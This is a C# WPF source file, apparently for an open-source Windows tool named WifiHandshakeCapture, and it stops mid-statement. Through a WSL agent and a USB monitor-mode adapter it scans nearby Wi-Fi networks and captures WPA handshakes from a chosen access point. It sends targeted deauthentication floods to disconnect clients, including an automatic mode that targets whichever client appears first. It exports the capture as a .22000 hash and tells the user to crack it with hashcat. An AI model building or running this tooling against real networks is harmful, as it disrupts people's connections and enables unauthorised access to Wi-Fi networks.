using System.Collections.ObjectModel;
using System.ComponentModel;
using System.Diagnostics;
using System.IO;
using System.Text;
using System.Text.Json;
using System.Text.RegularExpressions;
using System.Windows;
using System.Windows.Controls;
using System.Windows.Navigation;
using System.Windows.Threading;
using Microsoft.Win32;
using WifiHandshakeCapture.Services;

namespace WifiHandshakeCapture;

public partial class MainWindow : Window
{
    private readonly EnvironmentService _envService = new();
    private readonly WslKernelManager _kernel = new();
    private readonly UsbipdService _usbipd;
    private WslAgentClient? _agent;
    private readonly ObservableCollection<ApInfo> _targets = new();
    private readonly ObservableCollection<ClientInfo> _clients = new();
    private readonly ObservableCollection<UsbDeviceInfo> _usbDevices = new();
    private readonly SemaphoreSlim _readyLock = new(1, 1);
    private readonly object _logFileLock = new();

    private EnvironmentStatus? _status;
    private bool _agentReady;
    private bool _kernelApplied;
    private bool _captureRunning;
    private bool _deauthRunning;
    private bool _busy;
    private bool _closingHandled;
    private bool _closingInProgress;
    private bool _cleanupDone;
    private bool _saveInProgress;
    private bool _updatingClients;
    private bool _suppressTargetSelection;
    private string? _lastPcapWsl;
    private string? _pendingHandshakePcap;
    private string? _selectedClientMac;
    private string? _autoDeauthClient;
    private bool _handshakePending;
#if TEST_NO_ADMIN
    private bool _autoTestDone;
    private bool _autoTestSaveOk;
    private string? _autoTestSavePath;
#endif

    private static readonly Regex MacRegex = new("^([0-9a-fA-F]{2}:){5}[0-9a-fA-F]{2}$", RegexOptions.Compiled);

    public MainWindow()
    {
        InitializeComponent();
        _usbipd = new UsbipdService(_envService);
        TargetsGrid.ItemsSource = _targets;
        ClientsGrid.ItemsSource = _clients;
        UsbDeviceCombo.ItemsSource = _usbDevices;
        Loaded += MainWindow_Loaded;
        SetBusy(true);
    }

    private void SetBusy(bool busy)
    {
        _busy = busy;
        UpdateUiState();
    }

    private void UpdateUiState()
    {
        if (!IsLoaded) return;
        bool busy = _busy;
        bool hasUsbipd = _status?.UsbipdPath != null;
        CheckEnvButton.IsEnabled = !busy;
        InstallEnvButton.IsEnabled = !busy;
        RestoreConfigButton.IsEnabled = !busy;
        RefreshUsbButton.IsEnabled = !busy && hasUsbipd;
        ConnectAdapterButton.IsEnabled = !busy && hasUsbipd && UsbDeviceCombo.SelectedItem != null;
        ScanButton.IsEnabled = !busy && !_captureRunning;
        StartCaptureButton.IsEnabled = !busy && !_captureRunning;
        StopCaptureButton.IsEnabled = !busy && _captureRunning;
        SaveLastButton.IsEnabled = !busy && !string.IsNullOrEmpty(_lastPcapWsl);
        DeauthButton.IsEnabled = !busy && _captureRunning && !_deauthRunning;
        StopDeauthButton.IsEnabled = !busy && _deauthRunning;
        AutoDeauthCheckBox.IsEnabled = !busy && _captureRunning && !_deauthRunning;
    }

    private void Log(string message)
    {
        if (!Dispatcher.CheckAccess())
        {
            Dispatcher.BeginInvoke(new Action(() => Log(message)));
            return;
        }
        string line = $"[{DateTime.Now:HH:mm:ss}] {message}";
        if (LogTextBox.Text.Length > 200_000)
            LogTextBox.Text = LogTextBox.Text[^100_000..];
        LogTextBox.AppendText(line + Environment.NewLine);
        LogTextBox.ScrollToEnd();
        try
        {
            lock (_logFileLock)
            {
                Directory.CreateDirectory(AppPaths.LogDir);
                File.AppendAllText(AppPaths.LogFile, $"{DateTime.Now:yyyy-MM-dd HH:mm:ss.fff} {message}{Environment.NewLine}");
            }
        }
        catch { }
    }

    // ---------------- startup / environment ----------------

    private async void MainWindow_Loaded(object sender, RoutedEventArgs e)
    {
        try
        {
            Log("WifiHandshakeCapture 启动，版本 " + AppPaths.AppVersion);
            Log("作者：Rain48698  |  GitHub：https://github.com/Rain48698");
            Log("程序为开源项目，仅供用于研究测试，请勿用于违法行为！");
            if (File.Exists(AppPaths.WslConfigMarker))
            {
                Log("发现上次未恢复的 WSL 内核配置，先自动恢复...");
                await _kernel.RestoreAsync(Log);
            }
            await RefreshEnvironmentAsync();
        }
        catch (Exception ex)
        {
            Log("初始化失败: " + ex.Message);
        }
        finally
        {
            SetBusy(false);
        }
#if TEST_NO_ADMIN
        if (!string.IsNullOrEmpty(Environment.GetEnvironmentVariable("WIFI_TOOL_AUTOTEST_TARGET")))
            _ = RunAutoTestAsync();
#endif
    }

    private async Task RefreshEnvironmentAsync()
    {
        var st = await _envService.CheckAsync();
        _status = st;
        await Dispatcher.InvokeAsync(() =>
        {
            var sb = new StringBuilder();
            sb.AppendLine($"[{(st.IsAdmin ? "OK" : "FAIL")}] 管理员权限: {(st.IsAdmin ? "已提权" : "未提权（需要以管理员身份运行）")}");
            sb.AppendLine($"[{(st.WslAvailable ? "OK" : "MISSING")}] WSL: {(st.WslAvailable ? st.WslDetail : "不可用或未安装")}");
            sb.AppendLine($"[{(st.UsbipdPath != null ? "OK" : "MISSING")}] usbipd-win: {(st.UsbipdPath != null ? (st.UsbipdDetail.Length > 0 ? st.UsbipdDetail : st.UsbipdPath) : "未安装")}");
            sb.AppendLine($"[{(st.AssetsPresent ? "OK" : "MISSING")}] 程序资源(assets): {st.AssetsDetail}");
            sb.AppendLine($"[{(st.DistroImported ? "OK" : "INFO")}] 专用 WSL 发行版: {st.DistroDetail}");
            if (st.KernelSwitched) sb.AppendLine("[INFO] 当前 .wslconfig 指向定制内核（退出程序时会自动恢复）");
            EnvStatusText.Text = sb.ToString().TrimEnd();
        });
        await RefreshUsbDevicesAsync();
        UpdateUiState();
    }

    private async Task RefreshUsbDevicesAsync()
    {
        var list = await _envService.ListUsbDevicesAsync();
        await Dispatcher.InvokeAsync(() =>
        {
            var selected = UsbDeviceCombo.SelectedItem as UsbDeviceInfo;
            string? selectedBus = selected?.BusId;
            _usbDevices.Clear();
            foreach (var d in list) _usbDevices.Add(d);
            UsbDeviceInfo? want = selectedBus != null ? _usbDevices.FirstOrDefault(d => d.BusId == selectedBus) : null;
            var mt = _usbDevices.FirstOrDefault(d => d.IsMt7601u);
            var pick = want ?? mt ?? _usbDevices.FirstOrDefault();
            UsbDeviceCombo.SelectedItem = pick;
            if (pick != null)
                Log($"USB 设备: {pick.Display}");
            else if (_status?.UsbipdPath != null)
                Log("usbipd 未发现任何 USB 设备");
        });
    }

    private async void CheckEnvButton_Click(object sender, RoutedEventArgs e)
    {
        SetBusy(true);
        try
        {
            await RefreshEnvironmentAsync();
        }
        catch (Exception ex)
        {
            Log("检测环境失败: " + ex.Message);
        }
        finally { SetBusy(false); }
    }

    private async void InstallEnvButton_Click(object sender, RoutedEventArgs e)
    {
        SetBusy(true);
        try
        {
            Log("=== 一键安装/修复环境 ===");
            var st = await _envService.CheckAsync();
            _status = st;
            if (!st.WslAvailable)
            {
                var wsl = await _envService.InstallWslAsync(Log);
                if (wsl.RebootRequired)
                {
                    Log("WSL 组件需要重启电脑后生效。请重启后再次打开本程序。");
                    MessageBox.Show(this, "WSL 组件已启用，需要重启电脑后继续。\n\n请重启后再次打开本程序。", "需要重启",
                        MessageBoxButton.OK, MessageBoxImage.Information);
                    return;
                }
                if (!wsl.Ok)
                {
                    Log("WSL 安装未成功: " + wsl.Output);
                    MessageBox.Show(this, "WSL 自动安装未成功，请检查网络或手动安装 WSL2。\n\n" + TrimText(wsl.Output, 800),
                        "安装失败", MessageBoxButton.OK, MessageBoxImage.Warning);
                    return;
                }
            }
            else
            {
                Log("WSL 已可用，跳过 WSL 安装");
            }

            if (_envService.FindUsbipd() == null)
            {
                var usb = await _envService.InstallUsbipdAsync(Log);
                if (!usb.Ok)
                {
                    Log("usbipd-win 安装未成功: " + usb.Output);
                    MessageBox.Show(this, "usbipd-win 自动安装未成功。\n\n" + TrimText(usb.Output, 800),
                        "安装失败", MessageBoxButton.OK, MessageBoxImage.Warning);
                }
            }
            else
            {
                Log("usbipd-win 已安装，跳过");
            }

            await RefreshEnvironmentAsync();
        }
        catch (Exception ex)
        {
            Log("一键安装/修复失败: " + ex.Message);
            MessageBox.Show(this, "一键安装/修复失败: " + ex.Message, "错误", MessageBoxButton.OK, MessageBoxImage.Error);
        }
        finally { SetBusy(false); }
    }

    private async void RestoreConfigButton_Click(object sender, RoutedEventArgs e)
    {
        SetBusy(true);
        try
        {
            await StopAgentAsync();
            await _usbipd.DetachAsync(Log);
            await _kernel.RestoreAsync(Log);
            _kernelApplied = false;
            _agentReady = false;
            _captureRunning = false;
            _deauthRunning = false;
            await RefreshEnvironmentAsync();
        }
        catch (Exception ex)
        {
            Log("恢复 WSL 配置失败: " + ex.Message);
        }
        finally { SetBusy(false); }
    }

    private async void RefreshUsbButton_Click(object sender, RoutedEventArgs e)
    {
        SetBusy(true);
        try
        {
            if (_status == null) await RefreshEnvironmentAsync();
            else await RefreshUsbDevicesAsync();
        }
        catch (Exception ex) { Log("刷新 USB 设备失败: " + ex.Message); }
        finally { SetBusy(false); }
    }

    private async void ConnectAdapterButton_Click(object sender, RoutedEventArgs e)
    {
        SetBusy(true);
        try
        {
            await EnsureReadyAsync(forceReconnect: true);
            Log("环境与网卡已就绪，可以扫描或开始抓包");
        }
        catch (Exception ex)
        {
            Log("连接网卡失败: " + ex.Message);
            MessageBox.Show(this, "连接网卡失败: " + ex.Message, "错误", MessageBoxButton.OK, MessageBoxImage.Error);
        }
        finally { SetBusy(false); }
    }

    // ---------------- readiness pipeline ----------------

    private async Task EnsureReadyAsync(bool forceReconnect)
    {
        await _readyLock.WaitAsync();
        try
        {
            if (_status == null) _status = await _envService.CheckAsync();
#if !TEST_NO_ADMIN
            if (!_status.IsAdmin)
                throw new InvalidOperationException("当前不是管理员权限，无法管理 WSL / 绑定 USB 网卡");
#endif
            if (!_status.WslAvailable)
            {
                _status = await _envService.CheckAsync();
                if (!_status.WslAvailable)
                    throw new InvalidOperationException("未检测到可用的 WSL2，请先点击“一键安装/修复环境”");
            }
            if (_status.UsbipdPath == null)
            {
                _status = await _envService.CheckAsync();
                if (_status.UsbipdPath == null)
                    throw new InvalidOperationException("未安装 usbipd-win，请先点击“一键安装/修复环境”");
            }
            if (!AppPaths.AssetsPresent)
                throw new InvalidOperationException("assets 资源不完整，请确认 EXE 同目录下存在 assets\\bzImage 和 assets\\rootfs.tar.gz");

            if (!forceReconnect && _agentReady && _agent != null && _agent.IsRunning)
                return;

            await StopAgentAsync();

            if (!_kernelApplied)
            {
                await _kernel.ApplyAsync(Log);
                _kernelApplied = true;
            }

            await _envService.EnsureDistroAsync(Log);
            await RefreshUsbDevicesAsync();

            var dev = UsbDeviceCombo.SelectedItem as UsbDeviceInfo ??
                      _usbDevices.FirstOrDefault(d => d.IsMt7601u);
            if (dev == null)
                throw new InvalidOperationException("未找到 MT7601U USB 网卡（148f:7601），请插入网卡后点击“刷新设备”");

            await _usbipd.AttachAsync(dev, Log);
            await StartAgentAsync();

            bool prepared = false;
            Exception? lastEx = null;
            for (int i = 0; i < 4 && !prepared; i++)
            {
                try
                {
                    var r = await _agent!.CommandAsync("prepare", null, TimeSpan.FromSeconds(20));
                    string iface = r.TryGetProperty("iface", out var ip) ? ip.GetString() ?? "?" : "?";
                    Log($"WSL 内无线网卡已准备就绪: {iface} (monitor/radiotap)");
                    prepared = true;
                }
                catch (Exception ex)
                {
                    lastEx = ex;
                    Log($"准备无线网卡失败，重试 {i + 1}/4: {ex.Message}");
                    await Task.Delay(1000);
                }
            }
            if (!prepared)
                throw new InvalidOperationException("在 WSL 内准备无线网卡失败: " + lastEx?.Message);

            _agentReady = true;
            _status = await _envService.CheckAsync();
            await Dispatcher.InvokeAsync(UpdateEnvStatusFromCheck);
        }
        finally
        {
            _readyLock.Release();
            UpdateUiState();
        }
    }

    private void UpdateEnvStatusFromCheck()
    {
        var st = _status;
        if (st == null) return;
        var sb = new StringBuilder();
        sb.AppendLine($"[{(st.IsAdmin ? "OK" : "FAIL")}] 管理员权限: {(st.IsAdmin ? "已提权" : "未提权")}");
        sb.AppendLine($"[{(st.WslAvailable ? "OK" : "MISSING")}] WSL: {(st.WslAvailable ? st.WslDetail : "不可用或未安装")}");
        sb.AppendLine($"[{(st.UsbipdPath != null ? "OK" : "MISSING")}] usbipd-win: {(st.UsbipdPath != null ? st.UsbipdDetail : "未安装")}");
        sb.AppendLine($"[{(st.AssetsPresent ? "OK" : "MISSING")}] 程序资源(assets): {st.AssetsDetail}");
        sb.AppendLine($"[{(st.DistroImported ? "OK" : "INFO")}] 专用 WSL 发行版: {st.DistroDetail}");
        if (st.KernelSwitched) sb.AppendLine("[INFO] 当前 .wslconfig 指向定制内核（退出程序时会自动恢复）");
        EnvStatusText.Text = sb.ToString().TrimEnd();
    }

    private async Task StartAgentAsync()
    {
        var agent = new WslAgentClient();
        agent.EventReceived += OnAgentEvent;
        agent.LogReceived += m => Log(m);
        agent.ProcessExited += () => Dispatcher.BeginInvoke(new Action(() => HandleAgentExited(agent)));
        _agent = agent;
        _agentReady = false;
        await agent.StartAsync();
        _agentReady = true;
        Log("WSL 抓包助手已启动");
    }

    private async Task StopAgentAsync()
    {
        var old = _agent;
        _agent = null;
        _agentReady = false;
        if (old != null)
        {
            old.Stop();
            old.Dispose();
        }
        await Task.CompletedTask;
    }

    private void HandleAgentExited(WslAgentClient client)
    {
        if (!ReferenceEquals(_agent, client)) return;
        Log("WSL 抓包助手进程已退出");
        _agentReady = false;
        _captureRunning = false;
        _deauthRunning = false;
        UpdateUiState();
    }

    // ---------------- target & scan ----------------

    private async void ScanButton_Click(object sender, RoutedEventArgs e)
    {
        SetBusy(true);
        try
        {
            await EnsureReadyAsync(forceReconnect: false);
            ScanStatusText.Text = "扫描中...";
            Log("开始扫描 2.4GHz WiFi（约 8 秒）...");
            var r = await _agent!.CommandAsync("scan",
                new Dictionary<string, object?> { ["seconds"] = 8 }, TimeSpan.FromSeconds(25));
            var aps = new List<ApInfo>();
            if (r.TryGetProperty("aps", out var arr) && arr.ValueKind == JsonValueKind.Array)
            {
                foreach (var a in arr.EnumerateArray())
                {
                    int? rssi = null;
                    if (a.TryGetProperty("rssi", out var rp) && rp.ValueKind == JsonValueKind.Number && rp.TryGetInt32(out var rv))
                        rssi = rv;
                    int ch = a.TryGetProperty("channel", out var cp) && cp.TryGetInt32(out var cv) ? cv : 0;
                    aps.Add(new ApInfo
                    {
                        Ssid = a.TryGetProperty("ssid", out var sp) && sp.ValueKind == JsonValueKind.String ? sp.GetString() ?? "" : "",
                        Bssid = a.TryGetProperty("bssid", out var bp) ? bp.GetString() ?? "" : "",
                        Channel = ch,
                        Rssi = rssi,
                    });
                }
            }
            await Dispatcher.InvokeAsync(() =>
            {
                _suppressTargetSelection = true;
                _targets.Clear();
                foreach (var ap in aps) _targets.Add(ap);
                _suppressTargetSelection = false;
                ScanStatusText.Text = $"发现 {_targets.Count} 个 WiFi";
                if (_targets.Count > 0 && TargetsGrid.SelectedItem == null)
                {
                    TargetsGrid.SelectedIndex = 0;
                }
            });
            Log($"扫描完成，发现 {aps.Count} 个 WiFi");
        }
        catch (Exception ex)
        {
            ScanStatusText.Text = "扫描失败";
            Log("扫描失败: " + ex.Message);
            MessageBox.Show(this, "扫描失败: " + ex.Message, "错误", MessageBoxButton.OK, MessageBoxImage.Error);
        }
        finally { SetBusy(false); }
    }

    private void TargetsGrid_SelectionChanged(object sender, SelectionChangedEventArgs e)
    {
        if (_suppressTargetSelection) return;
        if (TargetsGrid.SelectedItem is ApInfo ap)
        {
            SsidTextBox.Text = ap.Ssid;
            BssidTextBox.Text = ap.Bssid;
            ChannelTextBox.Text = ap.Channel.ToString();
        }
    }

    private bool TryGetTarget(out string bssid, out string ssid, out int channel)
    {
        bssid = BssidTextBox.Text.Trim().ToLowerInvariant();
        ssid = SsidTextBox.Text.Trim();
        bool ok = true;
        if (!Regex.IsMatch(bssid, "^([0-9a-f]{2}:){5}[0-9a-f]{2}$")) ok = false;
        if (!int.TryParse(ChannelTextBox.Text.Trim(), out channel) || channel < 1 || channel > 14) ok = false;
        return ok;
    }

    // ---------------- capture ----------------

    private async void StartCaptureButton_Click(object sender, RoutedEventArgs e)
    {
        if (!TryGetTarget(out string bssid, out string ssid, out int channel))
        {
            MessageBox.Show(this, "请先扫描并选择目标，或手动填写合法的 BSSID（aa:bb:cc:dd:ee:ff）和 2.4GHz 信道（1-13，最多 14）。",
                "目标无效", MessageBoxButton.OK, MessageBoxImage.Warning);
            return;
        }
        SetBusy(true);
        try
        {
            await EnsureReadyAsync(forceReconnect: false);
            await Dispatcher.InvokeAsync(() =>
            {
                _clients.Clear();
                _selectedClientMac = null;
                _autoDeauthClient = null;
                _pendingHandshakePcap = null;
                _handshakePending = false;
                ClientMacTextBox.Text = "";
                HandshakeStatusText.Text = "";
                DeauthStatusText.Text = "";
                CaptureStatsText.Text = "抓包启动中...";
            });
            var r = await _agent!.CommandAsync("capture_start",
                new Dictionary<string, object?> { ["bssid"] = bssid, ["ssid"] = ssid, ["channel"] = channel },
                TimeSpan.FromSeconds(20));
            _captureRunning = true;
            _deauthRunning = false;
            string pcap = r.TryGetProperty("pcap", out var pp) ? pp.GetString() ?? "" : "";
            CaptureStatusText.Text = "抓包中";
            CaptureStatsText.Text = $"目标 {ssid} ({bssid}) 信道 {channel}，等待客户端/握手...";
            Log($"开始抓包: {ssid} ({bssid}) 信道 {channel}，临时文件 {pcap}");
        }
        catch (Exception ex)
        {
            Log("开始抓包失败: " + ex.Message);
            MessageBox.Show(this, "开始抓包失败: " + ex.Message, "错误", MessageBoxButton.OK, MessageBoxImage.Error);
        }
        finally { SetBusy(false); }
    }

    private async void StopCaptureButton_Click(object sender, RoutedEventArgs e)
    {
        try
        {
            if (_agent != null && _agent.IsRunning)
            {
                await _agent.CommandAsync("deauth_stop", null, TimeSpan.FromSeconds(5));
                await _agent.CommandAsync("capture_stop", null, TimeSpan.FromSeconds(10));
            }
        }
        catch (Exception ex)
        {
            Log("停止抓包时出错: " + ex.Message);
        }
        _captureRunning = false;
        _deauthRunning = false;
        CaptureStatusText.Text = "已停止";
        Log("已手动停止抓包");
        UpdateUiState();
    }

    // ---------------- deauth ----------------

    private void ClientsGrid_SelectionChanged(object sender, SelectionChangedEventArgs e)
    {
        if (_updatingClients) return;
        if (ClientsGrid.SelectedItem is ClientInfo c)
        {
            _selectedClientMac = c.Mac;
            ClientMacTextBox.Text = c.Mac;
            if (AutoDeauthCheckBox.IsChecked == true && _captureRunning && !_deauthRunning &&
                !string.Equals(_autoDeauthClient, c.Mac, StringComparison.OrdinalIgnoreCase))
            {
                _ = StartDeauthAsync(c.Mac, auto: true);
            }
        }
    }

    private int ParseClamped(TextBox tb, int def, int min, int max)
        => int.TryParse(tb.Text.Trim(), out int v) ? Math.Clamp(v, min, max) : def;

    private async Task StartDeauthAsync(string clientMac, bool auto)
    {
        if (!_captureRunning || _deauthRunning || _agent == null || !_agent.IsRunning) return;
        clientMac = clientMac.Trim().ToLowerInvariant();
        if (!MacRegex.IsMatch(clientMac))
        {
            Log("Deauth 失败: 客户端 MAC 格式无效: " + clientMac);
            return;
        }
        if (!TryGetTarget(out string bssid, out _, out _))
        {
            Log("Deauth 失败: 目标 BSSID/信道无效");
            return;
        }
        int rounds = ParseClamped(RoundsTextBox, 8, 1, 100);
        int interval = ParseClamped(IntervalTextBox, 800, 100, 10000);
        int packets = ParseClamped(PacketsTextBox, 3, 1, 20);
        try
        {
            _deauthRunning = true;
            _autoDeauthClient = clientMac;
            DeauthStatusText.Text = $"正在启动 Deauth（客户端 {clientMac}）...";
            UpdateUiState();
            await _agent.CommandAsync("deauth_start", new Dictionary<string, object?>
            {
                ["bssid"] = bssid,
                ["client"] = clientMac,
                ["rounds"] = rounds,
                ["interval_ms"] = interval,
                ["packets"] = packets,
            }, TimeSpan.FromSeconds(15));
            Log((auto ? "自动" : "手动") + $"定向 Deauth 已启动: 客户端 {clientMac}，{rounds} 轮 x {packets} 包，间隔 {interval}ms");
        }
        catch (Exception ex)
        {
            _deauthRunning = false;
            Log("启动 Deauth 失败: " + ex.Message);
            DeauthStatusText.Text = "Deauth 启动失败: " + ex.Message;
            UpdateUiState();
        }
    }

    private async Task ScheduleAutoDeauthRetryAsync()
    {
        for (int attempt = 0; attempt < 30; attempt++)
        {
            await Task.Delay(1000);
            if (!_captureRunning || _handshakePending || _closingHandled) return;
            if (AutoDeauthCheckBox.IsChecked != true) return;
            if (_deauthRunning) return;
            string? mac = null;
            var candidate = _clients.FirstOrDefault(c => c.Frames > 0) ?? _clients.FirstOrDefault();
            if (candidate != null) mac = candidate.Mac;
            if (string.IsNullOrEmpty(mac))
            {
                string typed = ClientMacTextBox.Text.Trim().ToLowerInvariant();
                if (MacRegex.IsMatch(typed)) mac = typed;
            }
            if (string.IsNullOrEmpty(mac)) continue;
            if (candidate != null)
            {
                _selectedClientMac = mac;
                _updatingClients = true;
                ClientsGrid.SelectedItem = candidate;
                _updatingClients = false;
                ClientMacTextBox.Text = mac;
            }
            await StartDeauthAsync(mac, auto: true);
            return;
        }
    }

    private async void DeauthButton_Click(object sender, RoutedEventArgs e)
    {
        if (!_captureRunning)
        {
            MessageBox.Show(this, "请先开始抓包，再发送 Deauth。", "提示", MessageBoxButton.OK, MessageBoxImage.Information);
            return;
        }
        string clientMac = ClientMacTextBox.Text.Trim().ToLowerInvariant();
        if (!MacRegex.IsMatch(clientMac) && _selectedClientMac != null)
            clientMac = _selectedClientMac;
        if (!MacRegex.IsMatch(clientMac))
        {
            MessageBox.Show(this, "请先在客户端列表中选择一个客户端，或手动填写客户端 MAC 地址。",
                "客户端无效", MessageBoxButton.OK, MessageBoxImage.Warning);
            return;
        }
        _deauthRunning = false;
        _autoDeauthClient = null;
        await StartDeauthAsync(clientMac, auto: false);
    }

    private async void StopDeauthButton_Click(object sender, RoutedEventArgs e)
    {
        try
        {
            if (_agent != null && _agent.IsRunning)
                await _agent.CommandAsync("deauth_stop", null, TimeSpan.FromSeconds(5));
        }
        catch (Exception ex) { Log("停止 Deauth 出错: " + ex.Message); }
        _deauthRunning = false;
        DeauthStatusText.Text = "Deauth 已停止";
        UpdateUiState();
    }

    // ---------------- agent events ----------------

    private void OnAgentEvent(JsonElement root)
    {
        Dispatcher.BeginInvoke(new Action(() => HandleAgentEvent(root)));
    }

    private void HandleAgentEvent(JsonElement root)
    {
        if (_closingHandled) return;
        string ev = root.TryGetProperty("event", out var ep) ? ep.GetString() ?? "" : "";
        string Str(string name) => root.TryGetProperty(name, out var p) && p.ValueKind == JsonValueKind.String ? p.GetString() ?? "" : "";
        int Int(string name) => root.TryGetProperty(name, out var p) && p.TryGetInt32(out int v) ? v : 0;

        switch (ev)
        {
            case "log":
                Log("[agent] " + Str("message"));
                break;
            case "error":
                Log("[agent 错误] " + Str("message"));
                break;
            case "clients":
                UpdateClients(root);
                break;
            case "stats":
                CaptureStatsText.Text = $"帧 {Int("frames")} | EAPOL {Int("eapol")} | 客户端 {Int("clients")} | 等待握手...";
                break;
            case "handshake":
                _pendingHandshakePcap = Str("pcap");
                _handshakePending = true;
                string pair = Str("pair");
                string client = Str("client");
                HandshakeStatusText.Text = $"检测到有效握手 ({pair})，客户端 {client}，正在停止抓包...";
                Log($"检测到握手 ({pair})！客户端 {client}，准备保存");
                break;
            case "deauth_round":
                DeauthStatusText.Text = $"Deauth 第 {Int("round")}/{Int("rounds")} 轮，已发送 {Int("sent")} 个包（{Str("client")}）";
                break;
            case "deauth_done":
                _deauthRunning = false;
                DeauthStatusText.Text = $"Deauth 结束（{Str("reason")}，共发送 {Int("sent")} 包）";
                Log($"Deauth 结束: {Str("reason")}，共发送 {Int("sent")} 包");
                UpdateUiState();
                if (Str("reason") == "finished" && _captureRunning && !_handshakePending &&
                    AutoDeauthCheckBox.IsChecked == true)
                {
                    _ = ScheduleAutoDeauthRetryAsync();
                }
                break;
            case "capture_stopped":
                _captureRunning = false;
                _deauthRunning = false;
                string pcap = Str("pcap");
                if (!string.IsNullOrEmpty(pcap)) _lastPcapWsl = pcap;
                string reason = Str("reason");
                CaptureStatusText.Text = reason == "handshake" ? "抓到握手，已停止" : "已停止";
                Log($"抓包已停止（原因: {reason}，帧数 {Int("frames")}，EAPOL {Int("eapol")}）");
                UpdateUiState();
                if (reason == "handshake" && !string.IsNullOrEmpty(_pendingHandshakePcap))
                {
                    string toSave = _pendingHandshakePcap;
                    _pendingHandshakePcap = null;
                    _ = PromptSaveAsync(toSave);
                }
                break;
        }
    }

    private void UpdateClients(JsonElement root)
    {
        if (!root.TryGetProperty("clients", out var arr) || arr.ValueKind != JsonValueKind.Array) return;
        var incoming = new List<ClientInfo>();
        foreach (var c in arr.EnumerateArray())
        {
            string mac = c.TryGetProperty("mac", out var mp) ? mp.GetString() ?? "" : "";
            int frames = c.TryGetProperty("frames", out var fp) && fp.TryGetInt32(out int fv) ? fv : 0;
            double age = c.TryGetProperty("age", out var ap) && ap.TryGetDouble(out double av) ? av : 0;
            if (mac.Length > 0) incoming.Add(new ClientInfo { Mac = mac, Frames = frames, Age = age });
        }

        string? keepMac = _selectedClientMac;
        _updatingClients = true;
        try
        {
            _clients.Clear();
            foreach (var c in incoming) _clients.Add(c);
            if (!string.IsNullOrEmpty(keepMac))
            {
                var match = _clients.FirstOrDefault(c => string.Equals(c.Mac, keepMac, StringComparison.OrdinalIgnoreCase));
                if (match != null) ClientsGrid.SelectedItem = match;
                else if (!_clients.Any(c => string.Equals(c.Mac, ClientMacTextBox.Text.Trim(), StringComparison.OrdinalIgnoreCase)))
                {
                    // 手动填写的 MAC 仍在保持，不要清空
                }
            }
        }
        finally
        {
            _updatingClients = false;
        }

        if (_captureRunning && AutoDeauthCheckBox.IsChecked == true && !_deauthRunning &&
            string.IsNullOrEmpty(_selectedClientMac) && _clients.Count > 0)
        {
            var first = _clients[0];
            if (!string.Equals(_autoDeauthClient, first.Mac, StringComparison.OrdinalIgnoreCase))
            {
                _selectedClientMac = first.Mac;
                _updatingClients = true;
                ClientsGrid.SelectedItem = first;
                _updatingClients = false;
                ClientMacTextBox.Text = first.Mac;
                _ = StartDeauthAsync(first.Mac, auto: true);
            }
        }
    }

    // ---------------- save ----------------

    private string DefaultCaptureName()
    {
        string ssid = SsidTextBox.Text.Trim();
        string bssid = BssidTextBox.Text.Trim().Replace(":", "-");
        if (ssid.Length == 0) ssid = "hidden";
        foreach (char c in Path.GetInvalidFileNameChars())
            ssid = ssid.Replace(c, '_');
        foreach (char c in Path.GetInvalidFileNameChars())
            bssid = bssid.Replace(c, '_');
        return $"{ssid}_{bssid}_{DateTime.Now:yyyyMMdd_HHmmss}.pcap";
    }

    private async Task PromptSaveAsync(string pcapWsl)
    {
        if (_saveInProgress || _closingHandled) return;
        if (string.IsNullOrEmpty(pcapWsl))
        {
            MessageBox.Show(this, "没有可保存的抓包文件。", "提示", MessageBoxButton.OK, MessageBoxImage.Information);
            return;
        }
        _saveInProgress = true;
        try
        {
#if TEST_NO_ADMIN
            if (!string.IsNullOrEmpty(_autoTestSavePath))
            {
                string autoPcap = _autoTestSavePath;
                if (!autoPcap.EndsWith(".pcap", StringComparison.OrdinalIgnoreCase)) autoPcap += ".pcap";
                string autoHash = Path.ChangeExtension(autoPcap, ".22000");
                _autoTestSaveOk = await SaveCaptureAsync(pcapWsl, autoPcap, autoHash, showDialogs: false);
                _autoTestDone = true;
                return;
            }
#endif
            var dlg = new SaveFileDialog
            {
                Title = "保存握手包",
                Filter = "抓包文件 (*.pcap)|*.pcap|所有文件 (*.*)|*.*",
                DefaultExt = ".pcap",
                AddExtension = true,
                FileName = DefaultCaptureName(),
                InitialDirectory = Environment.GetFolderPath(Environment.SpecialFolder.MyDocuments),
            };
            if (dlg.ShowDialog(this) != true)
            {
                Log("已取消保存；临时抓包仍保留，可点击“保存上次抓包...”重新保存");
                HandshakeStatusText.Text = "已抓到握手但取消了保存，可点击“保存上次抓包...”";
                return;
            }
            string pcapPath = dlg.FileName;
            if (!pcapPath.EndsWith(".pcap", StringComparison.OrdinalIgnoreCase))
                pcapPath += ".pcap";
            string hashPath = Path.ChangeExtension(pcapPath, ".22000");
            await SaveCaptureAsync(pcapWsl, pcapPath, hashPath, showDialogs: true);
        }
        catch (Exception ex)
        {
            Log("保存失败: " + ex.Message);
            HandshakeStatusText.Text = "保存失败: " + ex.Message;
            MessageBox.Show(this, "保存失败: " + ex.Message, "错误", MessageBoxButton.OK, MessageBoxImage.Error);
        }
        finally
        {
            _saveInProgress = false;
        }
    }

    private async Task<bool> SaveCaptureAsync(string pcapWsl, string pcapPath, string hashPath, bool showDialogs)
    {
        HandshakeStatusText.Text = "正在保存并转换为 .22000...";
        var r = await _agent!.CommandAsync("save", new Dictionary<string, object?>
        {
            ["pcap"] = pcapWsl,
            ["out_pcap"] = pcapPath,
            ["out_22000"] = hashPath,
        }, TimeSpan.FromSeconds(120));
        long pcapSize = r.TryGetProperty("pcap_size", out var ps) && ps.TryGetInt64(out long psz) ? psz : 0;
        long hashSize = r.TryGetProperty("hash_size", out var hs) && hs.TryGetInt64(out long hsz) ? hsz : 0;
        bool hashOk = r.TryGetProperty("hash_ok", out var hp) && hp.ValueKind == JsonValueKind.True;
        string detail = r.TryGetProperty("detail", out var dp) ? dp.GetString() ?? "" : "";
        Log($"已保存 pcap: {pcapPath} ({pcapSize} 字节)");
        if (hashOk)
        {
            Log($"已生成 .22000: {hashPath} ({hashSize} 字节)");
            HandshakeStatusText.Text = $"保存成功: {pcapPath} 以及 {hashPath}";
            if (showDialogs)
            {
                MessageBox.Show(this,
                    $"抓包与转换成功。\n\nPCAP: {pcapPath}\n22000: {hashPath}\n\n可用 hashcat -m 22000 对 .22000 文件跑密码。",
                    "成功", MessageBoxButton.OK, MessageBoxImage.Information);
            }
            return true;
        }
        Log("转换为 .22000 未生成有效文件: " + detail);
        HandshakeStatusText.Text = $"pcap 已保存: {pcapPath}；但 .22000 转换失败";
        if (showDialogs)
        {
            MessageBox.Show(this,
